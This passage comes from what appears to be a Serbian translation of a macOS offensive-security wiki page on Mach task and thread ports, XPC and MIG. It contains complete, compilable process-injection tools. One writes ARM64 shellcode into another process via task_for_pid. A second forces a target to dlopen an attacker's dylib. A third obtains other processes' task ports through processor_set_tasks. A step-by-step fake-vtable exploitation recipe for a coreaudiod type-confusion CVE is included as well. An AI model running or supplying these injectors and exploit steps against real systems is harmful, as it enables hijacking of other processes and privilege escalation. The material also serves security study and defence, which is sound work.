- `task_[get/set]_state`: Upravljanje stanjem zadatka
- i još toga što se može naći u [**mach/task.h**](https://github.com/phracker/MacOSX-SDKs/blob/master/MacOSX11.3.sdk/System/Library/Frameworks/Kernel.framework/Versions/A/Headers/mach/task.h)

> [!CAUTION]
> Imajte na umu da je, uz pravo SEND nad portom **drugog zadatka**, moguće obavljati takve radnje nad tim drugim zadatkom.

Pored toga, port zadatka je ujedno i port **`vm_map`**, koji pozivaocu omogućava da **čita memoriju unutar zadatka i manipuliše njome** pomoću funkcija kao što su `vm_read()` i `vm_write()`. To znači da zadatak koji ima prava SEND nad portom drugog zadatka može da **ubaci kod u taj zadatak**.

Imajte na umu da je i **kernel zadatak**, pa ako neko uspe da dobije **SEND dozvole** nad **`kernel_task`**, moći će da natera kernel da izvrši bilo šta (jailbreak).

- Pozovite `mach_task_self()` da biste **dobili ime** ovog porta za zadatak pozivaoca. Ovaj port se **nasleđuje** samo pri **`exec()`**; novi zadatak kreiran pomoću `fork()` dobija novi port zadatka (kao poseban slučaj, zadatak takođe dobija novi port zadatka posle `exec()`u suid binarnoj datoteci). Jedini način da se pokrene zadatak i dobije njegov port jeste da se izvede ["ples zamene portova"](https://robert.sesek.com/2014/1/changes_to_xnu_mach_ipc.html) tokom izvršavanja `fork()`.
- Ovo su ograničenja za pristup portu (iz `macos_task_policy` iz binarne datoteke `AppleMobileFileIntegrity`):
  - Ako aplikacija ima **`com.apple.security.get-task-allow` entitlement**, procesi **istog korisnika mogu da pristupe portu zadatka** (Xcode ga obično dodaje radi otklanjanja grešaka). Proces **notarizacije** neće dozvoliti taj entitlement u produkcionim izdanjima.
  - Aplikacije sa entitlementom **`com.apple.system-task-ports`** mogu da dobiju **port zadatka za bilo koji** proces, osim kernela. U starijim verzijama zvao se **`task_for_pid-allow`**. Dodeljuje se samo Apple aplikacijama.
  - **Root može da pristupi portovima zadataka** aplikacija koje **nisu** kompajlirane sa **hardened** runtime okruženjem (i koje nisu Apple aplikacije).

**Port imena zadatka:** Neprivilegovana verzija _porta zadatka_. Upućuje na zadatak, ali ne omogućava upravljanje njime. Izgleda da je jedino što je preko njega dostupno `task_info()`.

### <span class="translation-source-anchor" id="thread-ports"></span>Portovi niti

Niti takođe imaju pridružene portove, koji su vidljivi zadatku koji pozove **`task_threads`** i procesoru preko `processor_set_threads`. Pravo SEND nad portom niti omogućava korišćenje funkcija iz podsistema `thread_act`, kao što su:

- `thread_terminate`
- `thread_[get/set]_state`
- `act_[get/set]_state`
- `thread_[suspend/resume]`
- `thread_info`
- ...

Svaka nit može da dobije ovaj port pozivanjem **`mach_thread_sef`**.

### <span class="translation-source-anchor" id="shellcode-injection-in-thread-via-task-port"></span>Ubrizgavanje shellcode-a u nit preko porta zadatka

Shellcode možete preuzeti odavde:


{{#ref}}
../../macos-apps-inspecting-debugging-and-fuzzing/arm64-basic-assembly.md
{{#endref}}

{{#tabs}}
{{#tab name="mysleep.m"}}

```objectivec
// clang -framework Foundation mysleep.m -o mysleep
// codesign --entitlements entitlements.plist -s - mysleep

#import <Foundation/Foundation.h>

double performMathOperations() {
    double result = 0;
    for (int i = 0; i < 10000; i++) {
        result += sqrt(i) * tan(i) - cos(i);
    }
    return result;
}

int main(int argc, const char * argv[]) {
    @autoreleasepool {
        NSLog(@"Process ID: %d", [[NSProcessInfo processInfo]
processIdentifier]);
        while (true) {
            [NSThread sleepForTimeInterval:5];

            performMathOperations();  // Silent action

            [NSThread sleepForTimeInterval:5];
        }
    }
    return 0;
}
```

{{#endtab}}

{{#tab name="entitlements.plist"}}

```xml
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>com.apple.security.get-task-allow</key>
    <true/>
</dict>
</plist>
```

{{#endtab}}
{{#endtabs}}

**Kompajlirajte** prethodni program i dodajte **entitlements** da biste mogli da ubacite kod pod istim korisničkim nalogom (u suprotnom ćete morati da koristite **sudo**).<sup>[[3]](#references)</sup>

<details>

<summary>sc_injector.m</summary>

```objectivec
// gcc -framework Foundation -framework Appkit sc_injector.m -o sc_injector
// Based on https://gist.github.com/knightsc/45edfc4903a9d2fa9f5905f60b02ce5a?permalink_comment_id=2981669
// and on https://newosxbook.com/src.jl?tree=listings&file=inject.c


#import <Foundation/Foundation.h>
#import <AppKit/AppKit.h>
#include <mach/mach_vm.h>
#include <sys/sysctl.h>


#ifdef __arm64__

kern_return_t mach_vm_allocate
(
        vm_map_t target,
        mach_vm_address_t *address,
        mach_vm_size_t size,
        int flags
);

kern_return_t mach_vm_write
(
        vm_map_t target_task,
        mach_vm_address_t address,
        vm_offset_t data,
        mach_msg_type_number_t dataCnt
);


#else
#include <mach/mach_vm.h>
#endif


#define STACK_SIZE 65536
#define CODE_SIZE 128

// ARM64 shellcode that executes touch /tmp/lalala
char injectedCode[] = "\xff\x03\x01\xd1\xe1\x03\x00\x91\x60\x01\x00\x10\x20\x00\x00\xf9\x60\x01\x00\x10\x20\x04\x00\xf9\x40\x01\x00\x10\x20\x08\x00\xf9\x3f\x0c\x00\xf9\x80\x00\x00\x10\xe2\x03\x1f\xaa\x70\x07\x80\xd2\x01\x00\x00\xd4\x2f\x62\x69\x6e\x2f\x73\x68\x00\x2d\x63\x00\x00\x74\x6f\x75\x63\x68\x20\x2f\x74\x6d\x70\x2f\x6c\x61\x6c\x61\x6c\x61\x00";


int inject(pid_t pid){

    task_t remoteTask;

    // Get access to the task port of the process we want to inject into
    kern_return_t kr = task_for_pid(mach_task_self(), pid, &remoteTask);
    if (kr != KERN_SUCCESS) {
        fprintf (stderr, "Unable to call task_for_pid on pid %d: %d. Cannot continue!\n",pid, kr);
        return (-1);
    }
    else{
        printf("Gathered privileges over the task port of process: %d\n", pid);
    }

    // Allocate memory for the stack
    mach_vm_address_t remoteStack64 = (vm_address_t) NULL;
    mach_vm_address_t remoteCode64 = (vm_address_t) NULL;
    kr = mach_vm_allocate(remoteTask, &remoteStack64, STACK_SIZE, VM_FLAGS_ANYWHERE);

    if (kr != KERN_SUCCESS)
    {
        fprintf(stderr,"Unable to allocate memory for remote stack in thread: Error %s\n", mach_error_string(kr));
        return (-2);
    }
    else
    {

        fprintf (stderr, "Allocated remote stack @0x%llx\n", remoteStack64);
    }

    // Allocate memory for the code
    remoteCode64 = (vm_address_t) NULL;
    kr = mach_vm_allocate( remoteTask, &remoteCode64, CODE_SIZE, VM_FLAGS_ANYWHERE );

    if (kr != KERN_SUCCESS)
    {
        fprintf(stderr,"Unable to allocate memory for remote code in thread: Error %s\n", mach_error_string(kr));
        return (-2);
    }


    // Write the shellcode to the allocated memory
    kr = mach_vm_write(remoteTask,                   // Task port
	                   remoteCode64,                 // Virtual Address (Destination)
	                   (vm_address_t) injectedCode,  // Source
	                    0xa9);                       // Length of the source


    if (kr != KERN_SUCCESS)
    {
	fprintf(stderr,"Unable to write remote thread memory: Error %s\n", mach_error_string(kr));
	return (-3);
    }


    // Set the permissions on the allocated code memory
    kr  = vm_protect(remoteTask, remoteCode64, 0x70, FALSE, VM_PROT_READ | VM_PROT_EXECUTE);

    if (kr != KERN_SUCCESS)
    {
	fprintf(stderr,"Unable to set memory permissions for remote thread's code: Error %s\n", mach_error_string(kr));
	return (-4);
    }

    // Set the permissions on the allocated stack memory
    kr  = vm_protect(remoteTask, remoteStack64, STACK_SIZE, TRUE, VM_PROT_READ | VM_PROT_WRITE);

    if (kr != KERN_SUCCESS)
    {
	fprintf(stderr,"Unable to set memory permissions for remote thread's stack: Error %s\n", mach_error_string(kr));
	return (-4);
    }

    // Create thread to run shellcode
    struct arm_unified_thread_state remoteThreadState64;
    thread_act_t         remoteThread;

    memset(&remoteThreadState64, '\0', sizeof(remoteThreadState64) );

    remoteStack64 += (STACK_SIZE / 2); // this is the real stack
        //remoteStack64 -= 8;  // need alignment of 16

    const char* p = (const char*) remoteCode64;

    remoteThreadState64.ash.flavor = ARM_THREAD_STATE64;
    remoteThreadState64.ash.count = ARM_THREAD_STATE64_COUNT;
    remoteThreadState64.ts_64.__pc = (u_int64_t) remoteCode64;
    remoteThreadState64.ts_64.__sp = (u_int64_t) remoteStack64;

    printf ("Remote Stack 64  0x%llx, Remote code is %p\n", remoteStack64, p );

    kr = thread_create_running(remoteTask, ARM_THREAD_STATE64, // ARM_THREAD_STATE64,
    (thread_state_t) &remoteThreadState64.ts_64, ARM_THREAD_STATE64_COUNT , &remoteThread );

    if (kr != KERN_SUCCESS) {
        fprintf(stderr,"Unable to create remote thread: error %s", mach_error_string (kr));
        return (-3);
    }

    return (0);
}

pid_t pidForProcessName(NSString *processName) {
    NSArray *arguments = @[@"pgrep", processName];
    NSTask *task = [[NSTask alloc] init];
    [task setLaunchPath:@"/usr/bin/env"];
    [task setArguments:arguments];

    NSPipe *pipe = [NSPipe pipe];
    [task setStandardOutput:pipe];

    NSFileHandle *file = [pipe fileHandleForReading];

    [task launch];

    NSData *data = [file readDataToEndOfFile];
    NSString *string = [[NSString alloc] initWithData:data encoding:NSUTF8StringEncoding];

    return (pid_t)[string integerValue];
}

BOOL isStringNumeric(NSString *str) {
    NSCharacterSet* nonNumbers = [[NSCharacterSet decimalDigitCharacterSet] invertedSet];
    NSRange r = [str rangeOfCharacterFromSet: nonNumbers];
    return r.location == NSNotFound;
}

int main(int argc, const char * argv[]) {
    @autoreleasepool {
        if (argc < 2) {
            NSLog(@"Usage: %s <pid or process name>", argv[0]);
            return 1;
        }

        NSString *arg = [NSString stringWithUTF8String:argv[1]];
        pid_t pid;

        if (isStringNumeric(arg)) {
            pid = [arg intValue];
        } else {
            pid = pidForProcessName(arg);
            if (pid == 0) {
                NSLog(@"Error: Process named '%@' not found.", arg);
                return 1;
            }
            else{
                printf("Found PID of process '%s': %d\n", [arg UTF8String], pid);
            }
        }

        inject(pid);
    }

    return 0;
}
```

</details>

```bash
gcc -framework Foundation -framework Appkit sc_inject.m -o sc_inject
./inject <pi or string>
```

> [!TIP]
> Da bi ovo radilo na iOS-u, potreban vam je entitlement `dynamic-codesigning` kako biste mogli da memoriju u koju se može pisati učinite izvršivom.

### <span class="translation-source-anchor" id="dylib-injection-in-thread-via-task-port"></span>Umetanje dylib-a u nit preko Task porta

U macOS-u se **nitima** može manipulisati putem **Mach-a** ili korišćenjem **posix `pthread` API-ja**. Nit koju smo generisali u prethodnom postupku umetanja generisana je pomoću Mach API-ja, pa **nije usklađena sa posix-om**.

Bilo je moguće **umetnuti jednostavan shellcode** za izvršavanje komande zato što **nije morao da radi sa posix** kompatibilnim API-jima, već samo sa Mach-om. **Složeniji postupci umetanja** zahtevali bi da i **nit** bude **usklađena sa posix-om**.

Zato bi, da bi se **nit poboljšala**, trebalo da pozove **`pthread_create_from_mach_thread`**, što će **kreirati ispravan pthread**. Zatim bi taj novi pthread mogao da **pozove dlopen** kako bi **učitao dylib** iz sistema, pa je, umesto pisanja novog shellcode-a za obavljanje različitih radnji, moguće učitati prilagođene biblioteke.<sup>[[2]](#references)</sup>

Možete pronaći **primere dylib-ova** u (na primer, onaj koji generiše zapis u logu koji zatim možete da pratite):


{{#ref}}
../macos-library-injection/macos-dyld-hijacking-and-dyld_insert_libraries.md
{{#endref}}

<details>

<summary>dylib_injector.m</summary>

```objectivec
// gcc -framework Foundation -framework Appkit dylib_injector.m -o dylib_injector
// Based on http://newosxbook.com/src.jl?tree=listings&file=inject.c
#include <dlfcn.h>
#include <stdio.h>
#include <unistd.h>
#include <sys/types.h>
#include <mach/mach.h>
#include <mach/error.h>
#include <errno.h>
#include <stdlib.h>
#include <sys/sysctl.h>
#include <sys/mman.h>

#include <sys/stat.h>
#include <pthread.h>


#ifdef __arm64__
//#include "mach/arm/thread_status.h"

// Apple says: mach/mach_vm.h:1:2: error: mach_vm.h unsupported
// And I say, bullshit.
kern_return_t mach_vm_allocate
(
        vm_map_t target,
        mach_vm_address_t *address,
        mach_vm_size_t size,
        int flags
);

kern_return_t mach_vm_write
(
        vm_map_t target_task,
        mach_vm_address_t address,
        vm_offset_t data,
        mach_msg_type_number_t dataCnt
);


#else
#include <mach/mach_vm.h>
#endif


#define STACK_SIZE 65536
#define CODE_SIZE 128


char injectedCode[] =

    // "\x00\x00\x20\xd4" // BRK X0     ; // useful if you need a break :)

    // Call pthread_set_self

    "\xff\x83\x00\xd1" // SUB SP, SP, #0x20         ; Allocate 32 bytes of space on the stack for local variables
    "\xFD\x7B\x01\xA9" // STP X29, X30, [SP, #0x10] ; Save frame pointer and link register on the stack
    "\xFD\x43\x00\x91" // ADD X29, SP, #0x10        ; Set frame pointer to current stack pointer
    "\xff\x43\x00\xd1" // SUB SP, SP, #0x10         ; Space for the
    "\xE0\x03\x00\x91" // MOV X0, SP                ; (arg0)Store in the stack the thread struct
    "\x01\x00\x80\xd2" // MOVZ X1, 0                ; X1 (arg1) = 0;
    "\xA2\x00\x00\x10" // ADR X2, 0x14              ; (arg2)12bytes from here, Address where the new thread should start
    "\x03\x00\x80\xd2" // MOVZ X3, 0                ; X3 (arg3) = 0;
    "\x68\x01\x00\x58" // LDR X8, #44               ; load address of PTHRDCRT (pthread_create_from_mach_thread)
    "\x00\x01\x3f\xd6" // BLR X8                    ; call pthread_create_from_mach_thread
    "\x00\x00\x00\x14" // loop: b loop              ; loop forever

    // Call dlopen with the path to the library
    "\xC0\x01\x00\x10"  // ADR X0, #56  ; X0 => "LIBLIBLIB...";
    "\x68\x01\x00\x58"  // LDR X8, #44 ; load DLOPEN
    "\x01\x00\x80\xd2"  // MOVZ X1, 0 ; X1 = 0;
    "\x29\x01\x00\x91"  // ADD   x9, x9, 0  - I left this as a nop
    "\x00\x01\x3f\xd6"  // BLR X8     ; do dlopen()

    // Call pthread_exit
    "\xA8\x00\x00\x58"  // LDR X8, #20 ; load PTHREADEXT
    "\x00\x00\x80\xd2"  // MOVZ X0, 0 ; X1 = 0;
    "\x00\x01\x3f\xd6"  // BLR X8     ; do pthread_exit

    "PTHRDCRT"  // <-
    "PTHRDEXT"  // <-
    "DLOPEN__"  // <-
    "LIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIB"
    "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00"
    "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00"
    "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00"
    "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00"
    "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" ;




int inject(pid_t pid, const char *lib) {

    task_t remoteTask;
    struct stat buf;

    // Check if the library exists
    int rc = stat (lib, &buf);

    if (rc != 0)
    {
        fprintf (stderr, "Unable to open library file %s (%s) - Cannot inject\n", lib,strerror (errno));
        //return (-9);
    }

    // Get access to the task port of the process we want to inject into
    kern_return_t kr = task_for_pid(mach_task_self(), pid, &remoteTask);
    if (kr != KERN_SUCCESS) {
        fprintf (stderr, "Unable to call task_for_pid on pid %d: %d. Cannot continue!\n",pid, kr);
        return (-1);
    }
    else{
        printf("Gathered privileges over the task port of process: %d\n", pid);
    }

    // Allocate memory for the stack
    mach_vm_address_t remoteStack64 = (vm_address_t) NULL;
    mach_vm_address_t remoteCode64 = (vm_address_t) NULL;
    kr = mach_vm_allocate(remoteTask, &remoteStack64, STACK_SIZE, VM_FLAGS_ANYWHERE);

    if (kr != KERN_SUCCESS)
    {
        fprintf(stderr,"Unable to allocate memory for remote stack in thread: Error %s\n", mach_error_string(kr));
        return (-2);
    }
    else
    {

        fprintf (stderr, "Allocated remote stack @0x%llx\n", remoteStack64);
    }

    // Allocate memory for the code
    remoteCode64 = (vm_address_t) NULL;
    kr = mach_vm_allocate( remoteTask, &remoteCode64, CODE_SIZE, VM_FLAGS_ANYWHERE );

    if (kr != KERN_SUCCESS)
    {
        fprintf(stderr,"Unable to allocate memory for remote code in thread: Error %s\n", mach_error_string(kr));
        return (-2);
    }


    // Patch shellcode

    int i = 0;
    char *possiblePatchLocation = (injectedCode );
    for (i = 0 ; i < 0x100; i++)
    {

        // Patching is crude, but works.
        //
        extern void *_pthread_set_self;
        possiblePatchLocation++;


        uint64_t addrOfPthreadCreate = dlsym ( RTLD_DEFAULT, "pthread_create_from_mach_thread"); //(uint64_t) pthread_create_from_mach_thread;
        uint64_t addrOfPthreadExit = dlsym (RTLD_DEFAULT, "pthread_exit"); //(uint64_t) pthread_exit;
        uint64_t addrOfDlopen = (uint64_t) dlopen;

        if (memcmp (possiblePatchLocation, "PTHRDEXT", 8) == 0)
        {
            memcpy(possiblePatchLocation, &addrOfPthreadExit,8);
            printf ("Pthread exit  @%llx, %llx\n", addrOfPthreadExit, pthread_exit);
        }

        if (memcmp (possiblePatchLocation, "PTHRDCRT", 8) == 0)
        {
            memcpy(possiblePatchLocation, &addrOfPthreadCreate,8);
            printf ("Pthread create from mach thread @%llx\n", addrOfPthreadCreate);
        }

        if (memcmp(possiblePatchLocation, "DLOPEN__", 6) == 0)
        {
            printf ("DLOpen @%llx\n", addrOfDlopen);
            memcpy(possiblePatchLocation, &addrOfDlopen, sizeof(uint64_t));
        }

        if (memcmp(possiblePatchLocation, "LIBLIBLIB", 9) == 0)
        {
            strcpy(possiblePatchLocation, lib );
        }
    }

	// Write the shellcode to the allocated memory
    kr = mach_vm_write(remoteTask,                   // Task port
	                   remoteCode64,                 // Virtual Address (Destination)
	                   (vm_address_t) injectedCode,  // Source
	                    0xa9);                       // Length of the source


    if (kr != KERN_SUCCESS)
    {
        fprintf(stderr,"Unable to write remote thread memory: Error %s\n", mach_error_string(kr));
        return (-3);
    }


    // Set the permissions on the allocated code memory
    kr  = vm_protect(remoteTask, remoteCode64, 0x70, FALSE, VM_PROT_READ | VM_PROT_EXECUTE);

    if (kr != KERN_SUCCESS)
    {
        fprintf(stderr,"Unable to set memory permissions for remote thread's code: Error %s\n", mach_error_string(kr));
        return (-4);
    }

    // Set the permissions on the allocated stack memory
    kr  = vm_protect(remoteTask, remoteStack64, STACK_SIZE, TRUE, VM_PROT_READ | VM_PROT_WRITE);

    if (kr != KERN_SUCCESS)
    {
        fprintf(stderr,"Unable to set memory permissions for remote thread's stack: Error %s\n", mach_error_string(kr));
        return (-4);
    }


    // Create thread to run shellcode
    struct arm_unified_thread_state remoteThreadState64;
    thread_act_t         remoteThread;

    memset(&remoteThreadState64, '\0', sizeof(remoteThreadState64) );

    remoteStack64 += (STACK_SIZE / 2); // this is the real stack
        //remoteStack64 -= 8;  // need alignment of 16

    const char* p = (const char*) remoteCode64;

    remoteThreadState64.ash.flavor = ARM_THREAD_STATE64;
    remoteThreadState64.ash.count = ARM_THREAD_STATE64_COUNT;
    remoteThreadState64.ts_64.__pc = (u_int64_t) remoteCode64;
    remoteThreadState64.ts_64.__sp = (u_int64_t) remoteStack64;

    printf ("Remote Stack 64  0x%llx, Remote code is %p\n", remoteStack64, p );

    kr = thread_create_running(remoteTask, ARM_THREAD_STATE64, // ARM_THREAD_STATE64,
    (thread_state_t) &remoteThreadState64.ts_64, ARM_THREAD_STATE64_COUNT , &remoteThread );

    if (kr != KERN_SUCCESS) {
        fprintf(stderr,"Unable to create remote thread: error %s", mach_error_string (kr));
        return (-3);
    }

    return (0);
}



int main(int argc, const char * argv[])
{
    if (argc < 3)
	{
		fprintf (stderr, "Usage: %s _pid_ _action_\n", argv[0]);
		fprintf (stderr, "   _action_: path to a dylib on disk\n");
		exit(0);
	}

    pid_t pid = atoi(argv[1]);
    const char *action = argv[2];
    struct stat buf;

    int rc = stat (action, &buf);
    if (rc == 0) inject(pid,action);
    else
    {
        fprintf(stderr,"Dylib not found\n");
    }

}
```

</details>

```bash
gcc -framework Foundation -framework Appkit dylib_injector.m -o dylib_injector
./inject <pid-of-mysleep> </path/to/lib.dylib>
```

### <span class="translation-source-anchor" id="thread-hijacking-via-task-port"></span>Preuzimanje kontrole nad niti preko task porta <a href="#step-1-thread-hijacking" id="step-1-thread-hijacking"></a>

U ovoj tehnici preuzima se kontrola nad niti procesa:


{{#ref}}
macos-thread-injection-via-task-port.md
{{#endref}}

### <span class="translation-source-anchor" id="task-port-injection-detection"></span>Otkrivanje ubacivanja preko task porta

Pozivanje `task_for_pid` ili `thread_create_*` povećava brojač u strukturi task u kernelu, kojem se iz korisničkog režima može pristupiti pozivanjem task_info(task, TASK_EXTMOD_INFO, ...)

## <span class="translation-source-anchor" id="exception-ports"></span>Portovi za izuzetke

Kada u niti dođe do izuzetka, on se šalje portu za izuzetke koji je dodeljen toj niti. Ako ga nit ne obradi, šalje se portovima za izuzetke zadatka. Ako ga ni zadatak ne obradi, šalje se portu hosta, kojim upravlja launchd (gde će biti potvrđen njegov prijem). To se naziva trijaža izuzetaka.

Imajte u vidu da će, ako izveštaj nije pravilno obrađen, njime na kraju obično rukovati demon ReportCrash. Međutim, moguće je da izuzetkom upravlja druga nit u istom zadatku; to rade alati za prijavljivanje padova kao što je `PLCreashReporter`.

## <span class="translation-source-anchor" id="drugi-objekti"></span><span class="translation-source-anchor" id="other-objects"></span>Ostali objekti

### <span class="translation-source-anchor" id="clock"></span>Sat

Svaki korisnik može da pristupi informacijama o satu, ali za podešavanje vremena ili izmenu drugih postavki neophodne su root privilegije.

Za dobijanje informacija mogu se pozivati funkcije iz podsistema `clock`, kao što su: `clock_get_time`, `clock_get_attributtes` ili `clock_alarm`\
Za izmenu vrednosti može se koristiti podsistem `clock_priv` sa funkcijama kao što su `clock_set_time` i `clock_set_attributes`

### <span class="translation-source-anchor" id="processors-and-processor-set"></span>Procesori i skup procesora

API-ji za procesore omogućavaju upravljanje pojedinačnim logičkim procesorom pomoću funkcija kao što su `processor_start`, `processor_exit`, `processor_info` i `processor_get_assignment`.

Pored toga, API-ji za **skup procesora** omogućavaju grupisanje više procesora. Podrazumevani skup procesora može se dobiti pozivanjem **`processor_set_default`**.\
Ovo su neki zanimljivi API-ji za rad sa skupom procesora:

- `processor_set_statistics`
- `processor_set_tasks`: Vraća niz prava na slanje za sve zadatke u skupu procesora
- `processor_set_threads`: Vraća niz prava na slanje za sve niti u skupu procesora
- `processor_set_stack_usage`
- `processor_set_info`

Kao što je navedeno u [**ovoj objavi**](https://reverse.put.as/2014/05/05/about-the-processor_set_tasks-access-to-kernel-memory-vulnerability/), ranije je to omogućavalo zaobilaženje prethodno pomenute zaštite radi dobijanja task portova drugih procesa i upravljanja njima, pozivanjem **`processor_set_tasks`** i dobijanjem porta hosta za svaki proces.<sup>[[10]](#references)</sup>\
Danas su za korišćenje te funkcije potrebne root privilegije, a ona je zaštićena, pa ove portove možete dobiti samo za nezaštićene procese.<sup>[[10]](#references)</sup>

Možete to isprobati pomoću:

<details>

<summary><strong>kod za processor_set_tasks</strong></summary>

````c
// Main part of the code from https://newosxbook.com/articles/PST2.html
//gcc ./port_pid.c -o port_pid

#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <sys/sysctl.h>
#include <libproc.h>
#include <mach/mach.h>
#include <errno.h>
#include <string.h>
#include <mach/exception_types.h>
#include <mach/mach_host.h>
#include <mach/host_priv.h>
#include <mach/processor_set.h>
#include <mach/mach_init.h>
#include <mach/mach_port.h>
#include <mach/vm_map.h>
#include <mach/task.h>
#include <mach/task_info.h>
#include <mach/mach_traps.h>
#include <mach/mach_error.h>
#include <mach/thread_act.h>
#include <mach/thread_info.h>
#include <mach-o/loader.h>
#include <mach-o/nlist.h>
#include <sys/ptrace.h>

mach_port_t task_for_pid_workaround(int Pid)
{

  host_t        myhost = mach_host_self(); // host self is host priv if you're root anyway..
  mach_port_t   psDefault;
  mach_port_t   psDefault_control;

  task_array_t  tasks;
  mach_msg_type_number_t numTasks;
  int i;

   thread_array_t       threads;
   thread_info_data_t   tInfo;

  kern_return_t kr;

  kr = processor_set_default(myhost, &psDefault);

  kr = host_processor_set_priv(myhost, psDefault, &psDefault_control);
 if (kr != KERN_SUCCESS) { fprintf(stderr, "host_processor_set_priv failed with error %x\n", kr);
         mach_error("host_processor_set_priv",kr); exit(1);}

  printf("So far so good\n");

  kr = processor_set_tasks(psDefault_control, &tasks, &numTasks);
  if (kr != KERN_SUCCESS) { fprintf(stderr,"processor_set_tasks failed with error %x\n",kr); exit(1); }

  for (i = 0; i < numTasks; i++)
        {
                int pid;
                pid_for_task(tasks[i], &pid);
                printf("TASK %d PID :%d\n", i,pid);
				char pathbuf[PROC_PIDPATHINFO_MAXSIZE];
				if (proc_pidpath(pid, pathbuf, sizeof(pathbuf)) > 0) {
					printf("Command line: %s\n", pathbuf);
				} else {
					printf("proc_pidpath failed: %s\n", strerror(errno));
				}
            if (pid == Pid){
                printf("Found\n");
                return (tasks[i]);
            }
        }

   return (MACH_PORT_NULL);
} // end workaround



int main(int argc, char *argv[]) {
    /*if (argc != 2) {
        fprintf(stderr, "Usage: %s <PID>\n", argv[0]);
        return 1;
    }

    pid_t pid = atoi(argv[1]);
    if (pid <= 0) {
        fprintf(stderr, "Invalid PID. Please enter a numeric value greater than 0.\n");
        return 1;
    }*/

    int pid = 1;

    task_for_pid_workaround(pid);
    return 0;
}

```
````

</details>

## XPC

### <span class="translation-source-anchor" id="basic-information-1"></span>Osnovne informacije

XPC, skraćenica od XNU (kernela koji koristi macOS) inter-Process Communication, predstavlja okvir za **komunikaciju između procesa** na macOS-u i iOS-u. XPC obezbeđuje mehanizam za **bezbedno, asinhrono pozivanje metoda između različitih procesa** u sistemu. Deo je Appleovog bezbednosnog pristupa i omogućava **pravljenje aplikacija sa razdvojenim privilegijama**, u kojima svaka **komponenta** radi sa **samo onim dozvolama koje su joj potrebne** da obavi svoj zadatak, čime se ograničava moguća šteta ako proces bude kompromitovan.

Za više informacija o tome kako ova **komunikacija funkcioniše** i kako **može biti ranjiva**, pogledajte:


{{#ref}}
macos-xpc/
{{#endref}}

## MIG - Mach Interface Generator

MIG je napravljen da **pojednostavi proces pisanja koda za Mach IPC**. Razlog je to što programiranje RPC-a podrazumeva mnogo istih radnji (pakovanje argumenata, slanje poruke, raspakivanje podataka na serveru...).

MIC u osnovi **generiše potreban kod** za komunikaciju servera i klijenta na osnovu zadate definicije (u IDL-u - jeziku za definisanje interfejsa). Čak i ako je generisani kod neuredan, programer će samo morati da ga uveze, pa će njegov kod biti mnogo jednostavniji nego ranije.

Za više informacija pogledajte:


{{#ref}}
macos-mig-mach-interface-generator.md
{{#endref}}

## <span class="translation-source-anchor" id="mig-handler-type-confusion---fake-vtable-pointer-chain-hijack"></span>Zabuna oko tipa u MIG handleru -> preuzimanje kontrole pomoću lanca pokazivača lažne vtable

Ako MIG handler **pribavi C++ objekat na osnovu ID-a prosleđenog u Mach poruci** (npr. iz interne Object Map) i zatim **pretpostavi da je objekat određenog konkretnog tipa bez provere njegovog stvarnog dinamičkog tipa**, kasniji virtuelni pozivi mogu se izvršavati preko pokazivača koje kontroliše napadač. U `coreaudiod`od `com.apple.audio.audiohald` servis (CVE-2024-54529), `_XIOContext_Fetch_Workgroup_Port` koristio pronađeni `HALS_Object` kao `ioct` i izvršio vtable poziv putem:<sup>[[9]](#references)</sup>

```asm
mov rax, qword ptr [rdi]
call qword ptr [rax + 0x168]  ; indirect call through vtable slot
```

Pošto `rax` nastaje usled **višestrukih dereferenciranja**, za eksploataciju je potreban strukturisan lanac pokazivača, a ne jedno prepisivanje. Jedan raspored koji funkcioniše:

1. U **objektu na hipu čiji je tip pogrešno protumačen** (tretiranom kao `ioct`), postavite **pokazivač na pomeraju +0x68** ka memoriji pod kontrolom napadača.
2. U toj memoriji postavite **pokazivač na pomeraju +0x0** ka **lažnoj vtable**.
3. U lažnoj vtable upišite **cilj poziva na pomeraju +0x168**, tako da obrađivač skoči na kod koji je izabrao napadač pri dereferenciranju `[rax+0x168]`.

Konceptualno:

```
HALS_Object + 0x68  -> controlled_object
*(controlled_object + 0x0) -> fake_vtable
*(fake_vtable + 0x168)     -> RIP target
```

### <span class="translation-source-anchor" id="lldb-triage-to-anchor-the-gadget"></span>LLDB trijaža za utvrđivanje mesta gadgeta

1. **Postavite breakpoint na handler u kome dolazi do greške** (ili `mach_msg`/`dispatch_mig_server`) i izazovite pad da biste potvrdili lanac poziva (`HALB_MIGServer_server -> dispatch_mig_server -> _XIOContext_Fetch_Workgroup_Port`).
2. U okviru pada izvršite disasembliranje da biste utvrdili **pomeraj slota indirektnog poziva** (`call qword ptr [rax + 0x168]`).
3. Pregledajte registre i memoriju da biste proverili odakle potiču `rdi` (osnovni objekat) i `rax` (pokazivač na vtable) i da li su prethodno navedeni pomeraji dostupni pomoću podataka koje kontrolišete.
4. Koristite mapu pomeraja da rasporedite objekte na heapu duž lanca **0x68 -> 0x0 -> 0x168** i pretvorite zabunu oko tipova u pouzdano preuzimanje toka izvršavanja unutar Mach servisa.

## <span class="translation-source-anchor" id="литература"></span><span class="translation-source-anchor" id="references"></span>Literatura

- [1] [Mach portovi – Darling Docs](https://docs.darlinghq.org/internals/macos-specifics/mach-ports.html)
- [2] [Ubacivanje koda u macOS – knight.sc](https://knight.sc/malware/2019/03/15/code-injection-on-macos.html)
- [3] [knightsc/inject.c – ubacivanje dylib biblioteke pomoću dlopen u udaljeni Mach zadatak (Gist)](https://gist.github.com/knightsc/45edfc4903a9d2fa9f5905f60b02ce5a)
- [4] [Ne govorite svi odjednom: Podizanje privilegija na macOS-u lažiranjem audit tokena – Sector 7](https://sector7.computest.nl/post/2023-10-xpc-audit-token-spoofing/)
